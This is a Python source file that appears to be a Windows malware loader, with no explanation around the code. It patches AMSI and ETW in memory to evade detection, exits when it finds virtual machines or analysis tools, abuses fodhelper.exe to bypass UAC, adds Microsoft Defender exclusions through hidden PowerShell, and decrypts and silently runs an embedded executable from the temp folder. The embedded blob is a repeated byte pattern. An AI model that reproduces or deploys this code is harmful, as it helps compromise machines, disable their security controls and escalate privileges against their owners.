import ctypes, os, sys, time, random, string, tempfile, subprocess
from ctypes import wintypes

KEY = bytes.fromhex('407e4f329910f6033e2acbba72c2435af5941526cb68e77e2d0876c9ab4f6daa')
NONCE = bytes.fromhex('c7ab72a95b5f3d5744e4f372')
BLOB = bytes.fromhex('eb327a9ed1c039d0c497464a85a36728' * 40)

kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
ntdll = ctypes.WinDLL('ntdll', use_last_error=True)

VirtualProtect = kernel32.VirtualProtect
RtlMoveMemory = ctypes.cdll.msvcrt.memmove
PAGE_READWRITE = 4

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def bypass_amsi():
    try:
        amsi = ctypes.WinDLL('amsi')
        addr = ctypes.cast(amsi.AmsiScanBuffer, ctypes.c_void_p).value
        old = wintypes.DWORD()
        patch = b'\xb8\x57\x00\x07\x80\xc3'
        VirtualProtect(ctypes.c_void_p(addr), len(patch), PAGE_READWRITE, ctypes.byref(old))
        RtlMoveMemory(ctypes.c_void_p(addr), patch, len(patch))
        VirtualProtect(ctypes.c_void_p(addr), len(patch), old.value, ctypes.byref(old))
    except Exception:
        pass

def bypass_etw():
    try:
        addr = ctypes.cast(ntdll.EtwEventWrite, ctypes.c_void_p).value
        old = wintypes.DWORD()
        patch = b'\xc3'
        VirtualProtect(ctypes.c_void_p(addr), 1, PAGE_READWRITE, ctypes.byref(old))
        RtlMoveMemory(ctypes.c_void_p(addr), patch, 1)
        VirtualProtect(ctypes.c_void_p(addr), 1, old.value, ctypes.byref(old))
    except Exception:
        pass

def anti_sandbox():
    time.sleep(random.uniform(1.4, 3.6))
    bad = ['vmsrvc', 'vmusrvc', 'vboxservice', 'vboxtray', 'xenservice', 'wireshark', 'procmon', 'procexp', 'ollydbg', 'x64dbg', 'idaq', 'ida64']
    try:
        out = subprocess.check_output('tasklist', shell=True, stderr=subprocess.DEVNULL).decode(errors='ignore').lower()
        for b in bad:
            if b in out:
                sys.exit(0)
    except Exception:
        pass

def uac_bypass():
    if is_admin():
        return True
    try:
        import winreg
        cmd = f'"{sys.executable}" "{os.path.abspath(sys.argv[0])}"'
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, 'Software\\Classes\\ms-settings\\Shell\\Open\\command')
        winreg.SetValueEx(key, None, 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, 'DelegateExecute', 0, winreg.REG_SZ, '')
        winreg.CloseKey(key)
        subprocess.Popen(['fodhelper.exe'], shell=True)
        time.sleep(1.1)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, 'Software\\Classes\\ms-settings\\Shell\\Open\\command')
        except Exception:
            pass
        sys.exit(0)
    except Exception:
        return False

def defender_exclude(path):
    if not is_admin():
        return
    try:
        ps = f'Add-MpPreference -ExclusionPath "{path}" -ErrorAction SilentlyContinue'
        subprocess.run(['powershell', '-NoP', '-NonI', '-W', 'Hidden', '-C', ps], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        ps2 = f'Add-MpPreference -ExclusionProcess "{os.path.basename(sys.executable)}" -ErrorAction SilentlyContinue'
        subprocess.run(['powershell', '-NoP', '-NonI', '-W', 'Hidden', '-C', ps2], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def decrypt_and_run():
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    aes = AESGCM(KEY)
    payload = aes.decrypt(NONCE, BLOB, None)
    name = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10)) + '.exe'
    tmp = os.path.join(tempfile.gettempdir(), name)
    with open(tmp, 'wb') as f:
        f.write(payload)
    defender_exclude(tmp)
    defender_exclude(os.path.dirname(tmp))
    CREATE_NO_WINDOW = 0x08000000
    si = subprocess.STARTUPINFO()
    si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    si.wShowWindow = 0
    subprocess.Popen([tmp], startupinfo=si, creationflags=CREATE_NO_WINDOW, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
